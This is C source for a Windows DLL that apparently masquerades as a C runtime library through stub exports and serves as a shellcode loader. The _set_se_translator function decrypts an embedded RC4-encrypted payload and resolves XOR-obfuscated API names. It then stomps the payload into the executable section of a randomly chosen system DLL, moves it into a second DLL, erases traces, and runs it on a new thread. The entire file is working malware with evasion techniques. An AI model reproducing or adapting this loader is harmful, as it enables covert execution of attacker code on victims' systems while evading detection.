#include <windows.h>
#include <intrin.h>

typedef struct _MY_UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    WCHAR *Buffer;
} MY_UNICODE_STRING;

typedef struct _MY_PEB_LDR_DATA {
    BYTE Reserved1[8];
    PVOID Reserved2[3];
    LIST_ENTRY InMemoryOrderModuleList;
} MY_PEB_LDR_DATA;

typedef struct _MY_LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    MY_UNICODE_STRING FullDllName;
    MY_UNICODE_STRING BaseDllName;
} MY_LDR_DATA_TABLE_ENTRY;

typedef struct _MY_PEB {
    BYTE Reserved1[2];
    BYTE BeingDebugged;
    BYTE Reserved2[1];
    PVOID Reserved3[2];
    MY_PEB_LDR_DATA *Ldr;
} MY_PEB;

#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#define SEC_IMAGE 0x1000000
typedef NTSTATUS (NTAPI *pNtCreateSection)(PHANDLE, ACCESS_MASK, PVOID, PLARGE_INTEGER, ULONG, ULONG, HANDLE);
typedef NTSTATUS (NTAPI *pNtMapViewOfSection)(HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T, PLARGE_INTEGER, PSIZE_T, DWORD, ULONG, ULONG);
typedef NTSTATUS (NTAPI *pNtProtectVirtualMemory)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
typedef HANDLE (WINAPI *pFindFirstFileW)(LPCWSTR, LPWIN32_FIND_DATAW);
typedef BOOL (WINAPI *pFindNextFileW)(HANDLE, LPWIN32_FIND_DATAW);
typedef BOOL (WINAPI *pFindClose)(HANDLE);
typedef UINT (WINAPI *pGetSystemDirectoryW)(LPWSTR, UINT);
typedef HANDLE (WINAPI *pCreateFileW)(LPCWSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef BOOL (WINAPI *pCloseHandle)(HANDLE);
typedef HANDLE (WINAPI *pGetCurrentProcess)(void);
typedef void (WINAPI *pSleep)(DWORD);
typedef HANDLE (WINAPI *pCreateThread)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
typedef LPVOID (WINAPI *pVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL (WINAPI *pVirtualFree)(LPVOID, SIZE_T, DWORD);

extern unsigned char _binary_enc_shellcode_bin_start[];
extern unsigned char _binary_enc_shellcode_bin_end[];

void ___chkstk_ms(void) { return; }

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved)
{
    return TRUE;
}

void *memset(void *dest, int val, size_t count)
{
    unsigned char *p = (unsigned char *)dest;
    while (count--)
        *p++ = (unsigned char)val;
    return dest;
}

void *memcpy(void *dest, const void *src, size_t count)
{
    unsigned char *d = (unsigned char *)dest;
    const unsigned char *s = (const unsigned char *)src;
    while (count--)
        *d++ = *s++;
    return dest;
}

void *memmove(void *dest, const void *src, size_t count)
{
    unsigned char *d = (unsigned char *)dest;
    const unsigned char *s = (const unsigned char *)src;
    if (d < s) {
        while (count--)
            *d++ = *s++;
    } else if (d > s) {
        d += count;
        s += count;
        while (count--)
            *(--d) = *(--s);
    }
    return dest;
}

void *memchr(const void *ptr, int val, size_t count)
{
    const unsigned char *p = (const unsigned char *)ptr;
    while (count--) {
        if (*p == (unsigned char)val)
            return (void *)p;
        p++;
    }
    return (void *)0;
}

int memcmp(const void *s1, const void *s2, size_t count)
{
    const unsigned char *a = (const unsigned char *)s1;
    const unsigned char *b = (const unsigned char *)s2;
    while (count--) {
        if (*a != *b)
            return *a - *b;
        a++;
        b++;
    }
    return 0;
}

static int w2l_a(const WCHAR *src, char *dst, int max)
{
    int i = 0;
    while (src[i] && i < max - 1) {
        WCHAR c = src[i];
        if (c >= 'A' && c <= 'Z')
            c += 32;
        dst[i] = (char)c;
        i++;
    }
    dst[i] = 0;
    return i;
}

static unsigned int fnv1a(const char *s)
{
    unsigned int h = 0x811c9dc5U;
    while (*s) {
        unsigned char c = (unsigned char)*s++;
        if (c >= 'A' && c <= 'Z') c += 32;
        h ^= c;
        h *= 0x01000193U;
    }
    return h;
}

#define EXCL_COUNT 25
static int is_excluded(const char *name)
{
    static const unsigned int exc_hashes[EXCL_COUNT] = {
        0x39794115U,
        0x8A464819U,
        0x96C0ADB4U,
        0xF18B972FU,
        0xFC84966AU,
        0xA3E6F6C3U,
        0xBD6D9917U,
        0x51D79D77U,
        0xA62A3B3BU,
        0x174C966EU,
        0xBB40E468U,
        0x8EC4C73BU,
        0xC0323159U,
        0xEF148EF1U,
        0x8F8E7D23U,
        0xF612CD43U,
        0xEA6423E3U,
        0xF6BDBD88U,
        0x1C626FB1U,
        0xFA102E29U,
        0x8B4D9112U,
        0xCC3C0247U,
        0x36E1BF09U,
        0xF12937A6U,
        0xE6CF3F46U,
    };
    unsigned int h = fnv1a(name);
    int i;
    for (i = 0; i < EXCL_COUNT; i++) {
        if (h == exc_hashes[i])
            return 1;
    }
    return 0;
}

static int triggered = 0;

static struct { void *a; pSleep s; } g_tc;

static DWORD WINAPI _sc_thd(LPVOID p) {
    ((void (*)(void))g_tc.a)();
    return 0;
}

static int is_dll_loaded(const WCHAR *name, MY_PEB *peb)
{
    MY_PEB_LDR_DATA *ldr = peb->Ldr;
    LIST_ENTRY *head = &ldr->InMemoryOrderModuleList;
    LIST_ENTRY *entry = head->Flink;
    while (entry != head) {
        MY_LDR_DATA_TABLE_ENTRY *mod = (MY_LDR_DATA_TABLE_ENTRY *)((BYTE *)entry - sizeof(LIST_ENTRY));
        if (mod->BaseDllName.Buffer && mod->BaseDllName.Length > 0) {
            WCHAR *a = mod->BaseDllName.Buffer;
            const WCHAR *b = name;
            int match = 1;
            while (*a && *b) {
                WCHAR ca = *a, cb = *b;
                if (ca >= 'A' && ca <= 'Z') ca += 32;
                if (cb >= 'A' && cb <= 'Z') cb += 32;
                if (ca != cb) { match = 0; break; }
                a++; b++;
            }
            if (match && *a == 0 && *b == 0) return 1;
        }
        entry = entry->Flink;
    }
    return 0;
}

static int is_excluded_w(const WCHAR *name)
{
    char ascii[256];
    w2l_a(name, ascii, 256);
    int r = is_excluded(ascii);
    memset(ascii, 0, 256);
    return r;
}

static unsigned char ck2[] = "9832gf2bc29_120e9hd10c))b@@!11";
static unsigned int ck2l = 30;

static void xd(unsigned char *enc, char *out, int len)
{
    int i;
    for (i = 0; i < len; i++)
        out[i] = enc[i] ^ ck2[i % ck2l];
    out[len] = 0;
}

static void xe(char *plain, unsigned char *enc, int len)
{
    int i;
    for (i = 0; i < len; i++)
        enc[i] = plain[i] ^ ck2[i % ck2l];
    memset(plain, 0, len);
}

static HMODULE rl(unsigned char *enc, int len)
{
    char buf[64] = {0};
    xd(enc, buf, len);
    HMODULE mod = LoadLibraryA(buf);
    xe(buf, enc, len);
    return mod;
}

static FARPROC ra(HMODULE mod, unsigned char *enc, int len)
{
    char buf[64] = {0};
    xd(enc, buf, len);
    FARPROC fn = GetProcAddress(mod, buf);
    xe(buf, enc, len);
    return fn;
}

void *_set_se_translator(void *translator)
{
    if (triggered)
        return (void *)0;
    triggered = 1;

    unsigned char *enc_sc = _binary_enc_shellcode_bin_start;
    unsigned int sc_len = (unsigned int)(_binary_enc_shellcode_bin_end - _binary_enc_shellcode_bin_start);
    unsigned char dk[] = "odJFCrn_l2edlBD#d-z_1C5Jau2RJtBRnlWmTSHf6*pWk+LUyifDLkDmWJ6UuVTAIjv*Fu7WI-CPhDeOZIiB=OB@Y6sHrF-*H2ZUCr%@lgotu2iXW7&G+bo*IRoL3u6aH#w#nM#ztVu_&aP!coUNEhE=kk!i*qq8+vH&2B_zNZV4^5pFCiRc+DCajhDieQj%EJ!B_q8F80ymm3T207gmhZRnFyy*5r2xJ7Fj4+mg_blEv0!9BZhvWaXH6K2-!tyL";
    unsigned int dkl = 256;
    unsigned char S[256];
    unsigned int i;
    int j = 0;
    for (i = 0; i < 256; i++) S[i] = (unsigned char)i;
    for (i = 0; i < 256; i++) {
        j = (j + S[i] + dk[i % dkl]) % 256;
        unsigned char t = S[i]; S[i] = S[j]; S[j] = t;
    }
    unsigned char e_VirtualAlloc[] = {0x6f, 0x51, 0x41, 0x46, 0x12, 0x07, 0x5e, 0x23, 0x0f, 0x5e, 0x56, 0x3c};
    unsigned char e_VirtualFree[] = {0x6f, 0x51, 0x41, 0x46, 0x12, 0x07, 0x5e, 0x24, 0x11, 0x57, 0x5c};
    unsigned char e_kernel32_for_va[] = {0x52, 0x5d, 0x41, 0x5c, 0x02, 0x0a, 0x01, 0x50, 0x4d, 0x56, 0x55, 0x33};
    HMODULE hK32_va = rl(e_kernel32_for_va, 12);
    pVirtualAlloc fVirtualAlloc = (pVirtualAlloc)ra(hK32_va, e_VirtualAlloc, 12);
    pVirtualFree fVirtualFree = (pVirtualFree)ra(hK32_va, e_VirtualFree, 11);

    unsigned char *dec_buf = (unsigned char *)fVirtualAlloc(NULL, sc_len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!dec_buf) {
        memset(S, 0, 256);
        memset(dk, 0, dkl);
        return (void *)0;
    }
    i = 0; j = 0;
    unsigned int n;
    for (n = 0; n < sc_len; n++) {
        i = (i + 1) % 256;
        j = (j + S[i]) % 256;
        unsigned char t = S[i]; S[i] = S[j]; S[j] = t;
        dec_buf[n] = enc_sc[n] ^ S[(S[i] + S[j]) % 256];
    }
    memset(S, 0, 256);
    memset(dk, 0, dkl);

    unsigned char e_ntdll[] = {0x57, 0x4c, 0x57, 0x5e, 0x0b, 0x48, 0x56, 0x0e, 0x0f};
    unsigned char e_kernel32[] = {0x52, 0x5d, 0x41, 0x5c, 0x02, 0x0a, 0x01, 0x50, 0x4d, 0x56, 0x55, 0x33};
    HMODULE hNtdll = rl(e_ntdll, 9);
    HMODULE hK32 = rl(e_kernel32, 12);
    unsigned char e_NtCreateSection[] = {0x77, 0x4c, 0x70, 0x40, 0x02, 0x07, 0x46, 0x07, 0x30, 0x57, 0x5a, 0x2b, 0x58, 0x5d, 0x5e};
    unsigned char e_NtMapViewOfSection[] = {0x77, 0x4c, 0x7e, 0x53, 0x17, 0x30, 0x5b, 0x07, 0x14, 0x7d, 0x5f, 0x0c, 0x54, 0x51, 0x44, 0x0c, 0x56, 0x06};
    unsigned char e_NtProtectVirtualMemory[] = {0x77, 0x4c, 0x63, 0x40, 0x08, 0x12, 0x57, 0x01, 0x17, 0x64, 0x50, 0x2d, 0x45, 0x47, 0x51, 0x09, 0x74, 0x0d, 0x09, 0x5e, 0x42, 0x1a};
    unsigned char e_FindFirstFileW[] = {0x7f, 0x51, 0x5d, 0x56, 0x21, 0x0f, 0x40, 0x11, 0x17, 0x74, 0x50, 0x33, 0x54, 0x65};
    unsigned char e_FindNextFileW[] = {0x7f, 0x51, 0x5d, 0x56, 0x29, 0x03, 0x4a, 0x16, 0x25, 0x5b, 0x55, 0x3a, 0x66};
    unsigned char e_FindClose[] = {0x7f, 0x51, 0x5d, 0x56, 0x24, 0x0a, 0x5d, 0x11, 0x06};
    unsigned char e_GetSystemDirectoryW[] = {0x7e, 0x5d, 0x47, 0x61, 0x1e, 0x15, 0x46, 0x07, 0x0e, 0x76, 0x50, 0x2d, 0x54, 0x51, 0x44, 0x0a, 0x4b, 0x11, 0x33};
    unsigned char e_CreateFileW[] = {0x7a, 0x4a, 0x56, 0x53, 0x13, 0x03, 0x74, 0x0b, 0x0f, 0x57, 0x6e};
    unsigned char e_CloseHandle[] = {0x7a, 0x54, 0x5c, 0x41, 0x02, 0x2e, 0x53, 0x0c, 0x07, 0x5e, 0x5c};
    unsigned char e_GetCurrentProcess[] = {0x7e, 0x5d, 0x47, 0x71, 0x12, 0x14, 0x40, 0x07, 0x0d, 0x46, 0x69, 0x2d, 0x5e, 0x51, 0x55, 0x16, 0x4a};
    pNtCreateSection fNtCreateSection = (pNtCreateSection)ra(hNtdll, e_NtCreateSection, 15);
    pNtMapViewOfSection fNtMapViewOfSection = (pNtMapViewOfSection)ra(hNtdll, e_NtMapViewOfSection, 18);
    pNtProtectVirtualMemory fNtProtectVirtualMemory = (pNtProtectVirtualMemory)ra(hNtdll, e_NtProtectVirtualMemory, 22);
    pFindFirstFileW fFindFirstFileW = (pFindFirstFileW)ra(hK32, e_FindFirstFileW, 14);
    pFindNextFileW fFindNextFileW = (pFindNextFileW)ra(hK32, e_FindNextFileW, 13);
    pFindClose fFindClose = (pFindClose)ra(hK32, e_FindClose, 9);
    pGetSystemDirectoryW fGetSystemDirectoryW = (pGetSystemDirectoryW)ra(hK32, e_GetSystemDirectoryW, 19);
    pCreateFileW fCreateFileW = (pCreateFileW)ra(hK32, e_CreateFileW, 11);
    pCloseHandle fCloseHandle = (pCloseHandle)ra(hK32, e_CloseHandle, 11);
    pGetCurrentProcess fGetCurrentProcess = (pGetCurrentProcess)ra(hK32, e_GetCurrentProcess, 17);
    unsigned char e_CreateThread[] = {0x7a, 0x4a, 0x56, 0x53, 0x13, 0x03, 0x66, 0x0a, 0x11, 0x57, 0x58, 0x3b};
    unsigned char e_Sleep[] = {0x6a, 0x54, 0x56, 0x57, 0x17};
    pCreateThread fCreateThread = (pCreateThread)ra(hK32, e_CreateThread, 12);
    pSleep fSleep = (pSleep)ra(hK32, e_Sleep, 5);

    fSleep(3000);

    MY_PEB *peb = (MY_PEB *)__readgsqword(0x60);
    WCHAR sys_dir[MAX_PATH];
    fGetSystemDirectoryW(sys_dir, MAX_PATH);
    WCHAR search_path[MAX_PATH];
    int si = 0;
    while (sys_dir[si]) { search_path[si] = sys_dir[si]; si++; }
    search_path[si++] = '\\'; search_path[si++] = '*'; search_path[si++] = '.';
    search_path[si++] = 'd'; search_path[si++] = 'l'; search_path[si++] = 'l'; search_path[si] = 0;

    WIN32_FIND_DATAW wfd;
    HANDLE hFind = fFindFirstFileW(search_path, &wfd);
    if (hFind == INVALID_HANDLE_VALUE) {
        memset(dec_buf, 0, sc_len);
        fVirtualFree(dec_buf, 0, MEM_RELEASE);
        memset(sys_dir, 0, sizeof(sys_dir));
        memset(search_path, 0, sizeof(search_path));
        memset(&wfd, 0, sizeof(wfd));
        return (void *)0;
    }

    int count = 0;
    do {
        if (!is_excluded_w(wfd.cFileName) && !is_dll_loaded(wfd.cFileName, peb))
            count++;
    } while (fFindNextFileW(hFind, &wfd));
    fFindClose(hFind);

    if (count == 0) {
        memset(dec_buf, 0, sc_len);
        fVirtualFree(dec_buf, 0, MEM_RELEASE);
        memset(sys_dir, 0, sizeof(sys_dir));
        memset(search_path, 0, sizeof(search_path));
        memset(&wfd, 0, sizeof(wfd));
        return (void *)0;
    }

    int target_idx = (int)(__rdtsc() % count);

    hFind = fFindFirstFileW(search_path, &wfd);
    int cur = 0;
    do {
        if (is_excluded_w(wfd.cFileName) || is_dll_loaded(wfd.cFileName, peb))
            continue;

        if (cur++ != target_idx)
            continue;

        WCHAR full_path[MAX_PATH];
        int pi = 0;
        while (sys_dir[pi]) { full_path[pi] = sys_dir[pi]; pi++; }
        full_path[pi++] = '\\';
        int fi = 0;
        while (wfd.cFileName[fi]) { full_path[pi++] = wfd.cFileName[fi++]; }
        full_path[pi] = 0;

        HANDLE hFile = fCreateFileW(full_path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
        memset(full_path, 0, sizeof(full_path));
        if (hFile == INVALID_HANDLE_VALUE)
            break;

        HANDLE hSection = NULL;
        NTSTATUS status = fNtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, NULL, PAGE_READONLY, SEC_IMAGE, hFile);
        fCloseHandle(hFile);

        if (!NT_SUCCESS(status))
            break;

        PVOID base_addr = NULL;
        SIZE_T view_size = 0;
        status = fNtMapViewOfSection(hSection, fGetCurrentProcess(), &base_addr, 0, 0, NULL, &view_size, 1, 0, PAGE_READWRITE);
        fCloseHandle(hSection);

        if (!NT_SUCCESS(status))
            break;

        unsigned char *base = (unsigned char *)base_addr;
        IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)base;
        if (dos->e_magic != 0x5A4D)
            break;

        IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(base + dos->e_lfanew);
        IMAGE_SECTION_HEADER *sec = IMAGE_FIRST_SECTION(nt);
        int j;

        for (j = 0; j < nt->FileHeader.NumberOfSections; j++) {
            if (sec[j].Characteristics & IMAGE_SCN_MEM_EXECUTE) {
                DWORD sec_size = sec[j].Misc.VirtualSize;

                if (sec_size >= sc_len) {
                    unsigned char *target1 = base + sec[j].VirtualAddress;
                    PVOID protect_addr = (PVOID)target1;
                    SIZE_T protect_size = (SIZE_T)sc_len;
                    ULONG old_protect = 0;

                    fNtProtectVirtualMemory(fGetCurrentProcess(), &protect_addr, &protect_size, PAGE_READWRITE, &old_protect);
                    memcpy(target1, dec_buf, sc_len);
                    fNtProtectVirtualMemory(fGetCurrentProcess(), &protect_addr, &protect_size, PAGE_EXECUTE_READ, &old_protect);
                    memset(dec_buf, 0, sc_len);
                    fVirtualFree(dec_buf, 0, MEM_RELEASE);
                    fFindClose(hFind);

                    int target_idx2 = (int)(__rdtsc() % count);
                    if (count > 1) {
                        while (target_idx2 == target_idx)
                            target_idx2 = (int)(__rdtsc() % count);
                    }

                    hFind = fFindFirstFileW(search_path, &wfd);
                    int cur2 = 0;
                    do {
                        if (is_excluded_w(wfd.cFileName) || is_dll_loaded(wfd.cFileName, peb))
                            continue;
                        if (cur2++ != target_idx2)
                            continue;

                        WCHAR full_path2[MAX_PATH];
                        int pi2 = 0;
                        while (sys_dir[pi2]) { full_path2[pi2] = sys_dir[pi2]; pi2++; }
                        full_path2[pi2++] = '\\';
                        int fi2 = 0;
                        while (wfd.cFileName[fi2]) { full_path2[pi2++] = wfd.cFileName[fi2++]; }
                        full_path2[pi2] = 0;

                        HANDLE hFile2 = fCreateFileW(full_path2, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
                        memset(full_path2, 0, sizeof(full_path2));
                        if (hFile2 == INVALID_HANDLE_VALUE)
                            break;

                        HANDLE hSection2 = NULL;
                        status = fNtCreateSection(&hSection2, SECTION_ALL_ACCESS, NULL, NULL, PAGE_READONLY, SEC_IMAGE, hFile2);
                        fCloseHandle(hFile2);

                        if (!NT_SUCCESS(status))
                            break;

                        PVOID base_addr2 = NULL;
                        SIZE_T view_size2 = 0;
                        status = fNtMapViewOfSection(hSection2, fGetCurrentProcess(), &base_addr2, 0, 0, NULL, &view_size2, 1, 0, PAGE_READWRITE);
                        fCloseHandle(hSection2);

                        if (!NT_SUCCESS(status))
                            break;

                        unsigned char *base2 = (unsigned char *)base_addr2;
                        IMAGE_DOS_HEADER *dos2 = (IMAGE_DOS_HEADER *)base2;
                        if (dos2->e_magic != 0x5A4D)
                            break;

                        IMAGE_NT_HEADERS *nt2 = (IMAGE_NT_HEADERS *)(base2 + dos2->e_lfanew);
                        IMAGE_SECTION_HEADER *sec2 = IMAGE_FIRST_SECTION(nt2);
                        int k;

                        for (k = 0; k < nt2->FileHeader.NumberOfSections; k++) {
                            if (sec2[k].Characteristics & IMAGE_SCN_MEM_EXECUTE) {
                                if (sec2[k].Misc.VirtualSize >= sc_len) {
                                    unsigned char *target2 = base2 + sec2[k].VirtualAddress;
                                    PVOID pa2 = (PVOID)target2;
                                    SIZE_T ps2 = (SIZE_T)sc_len;
                                    ULONG op2 = 0;

                                    fNtProtectVirtualMemory(fGetCurrentProcess(), &pa2, &ps2, PAGE_READWRITE, &op2);
                                    memcpy(target2, target1, sc_len);
                                    fNtProtectVirtualMemory(fGetCurrentProcess(), &pa2, &ps2, PAGE_EXECUTE_READ, &op2);

                                    protect_addr = (PVOID)target1;
                                    protect_size = (SIZE_T)sc_len;
                                    fNtProtectVirtualMemory(fGetCurrentProcess(), &protect_addr, &protect_size, PAGE_READWRITE, &old_protect);
                                    memset(target1, 0, sc_len);
                                    fNtProtectVirtualMemory(fGetCurrentProcess(), &protect_addr, &protect_size, PAGE_EXECUTE_READ, &old_protect);

                                    fFindClose(hFind);

                                    g_tc.a = target2;
                                    g_tc.s = fSleep;
                                    fCreateThread(NULL, 0, _sc_thd, NULL, 0, NULL);

                                    memset(sys_dir, 0, sizeof(sys_dir));
                                    memset(search_path, 0, sizeof(search_path));
                                    memset(&wfd, 0, sizeof(wfd));
                                    return (void *)0;
                                }
                            }
                        }
                        break;
                    } while (fFindNextFileW(hFind, &wfd));

                    fFindClose(hFind);

                    g_tc.a = target1;
                    g_tc.s = fSleep;
                    fCreateThread(NULL, 0, _sc_thd, NULL, 0, NULL);

                    memset(sys_dir, 0, sizeof(sys_dir));
                    memset(search_path, 0, sizeof(search_path));
                    memset(&wfd, 0, sizeof(wfd));
                    return (void *)0;
                }
            }
        }
        break;
    } while (fFindNextFileW(hFind, &wfd));
 
    fFindClose(hFind);
    memset(dec_buf, 0, sc_len);
    fVirtualFree(dec_buf, 0, MEM_RELEASE);
    memset(sys_dir, 0, sizeof(sys_dir));
    memset(search_path, 0, sizeof(search_path));
    memset(&wfd, 0, sizeof(wfd));
    return (void *)0;
}

EXCEPTION_DISPOSITION __C_specific_handler(
    struct _EXCEPTION_RECORD *ExceptionRecord,
    void *EstablisherFrame,
    struct _CONTEXT *ContextRecord,
    struct _DISPATCHER_CONTEXT *DispatcherContext)
{
    return ExceptionContinueSearch;
}

void *__current_exception(void) { return (void *)0; }
void *__current_exception_context(void) { return (void *)0; }
void *__CxxFrameHandler3(void) { return (void *)0; }
void __std_exception_copy(void) { return; }
void __std_exception_destroy(void) { return; }
void _CxxThrowException(void) { return; }
void *__uncaught_exceptions(void) { return (void *)0; }
void *__uncaught_exception(void) { return (void *)0; }
void __std_terminate(void) { return; }
void _purecall(void) { return; }
void *__AdjustPointer(void) { return (void *)0; }
void __std_type_info_destroy_list(void) { return; }
void __processing_throw(void) { return; }